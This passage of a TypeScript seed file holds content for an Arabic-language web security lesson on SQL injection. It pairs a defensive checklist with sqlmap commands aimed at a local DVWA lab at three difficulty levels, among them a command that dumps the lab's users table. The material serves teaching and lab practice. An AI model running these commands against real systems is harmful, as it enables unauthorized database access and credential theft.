    code: `قائمة التحقق للحماية من SQLi:
✅ استخدم Prepared Statements دائماً
✅ استخدم ORM (مثل Laravel Eloquent أو Django ORM)
✅ تحقق من نوع المدخلات (Input Validation)
✅ استخدم Whitelist للمدخلات المسموحة
✅ قلل صلاحيات حساب قاعدة البيانات (Least Privilege)
✅ أخفِ رسائل الخطأ التفصيلية عن المستخدمين
✅ استخدم WAF
✅ حدّث البرمجيات والمكتبات باستمرار
✅ افحص الكود بأدوات SAST
✅ اختبر التطبيق دورياً`,
  },

  // Quick Summary
  { type: 'heading', heading: 'H2', content: 'ملخص الأوامر السريع' },
  {
    type: 'code',
    language: 'bash',
    code: `# --- LOW LEVEL ---
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="security=low; PHPSESSID=xxx" --dbs --batch

# --- MEDIUM LEVEL ---
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="security=medium; PHPSESSID=xxx" \\
       --data="id=1&Submit=Submit" --dbs --batch

# --- HIGH LEVEL ---
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="security=high; PHPSESSID=xxx" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       --dbs --batch

# --- استخراج كامل ---
sqlmap -u "URL" --cookie="xxx" -D dvwa -T users --dump --batch`,
  },
  {
    type: 'link',
    linkUrl: 'https://portswigger.net/web-security/sql-injection',
    linkText: 'PortSwigger SQL Injection Guide',
  },
]

export const sqliLessonContent: LessonContentSeed[] = blocks.map((block, index) => ({
  ...block,
  order: index,
}))
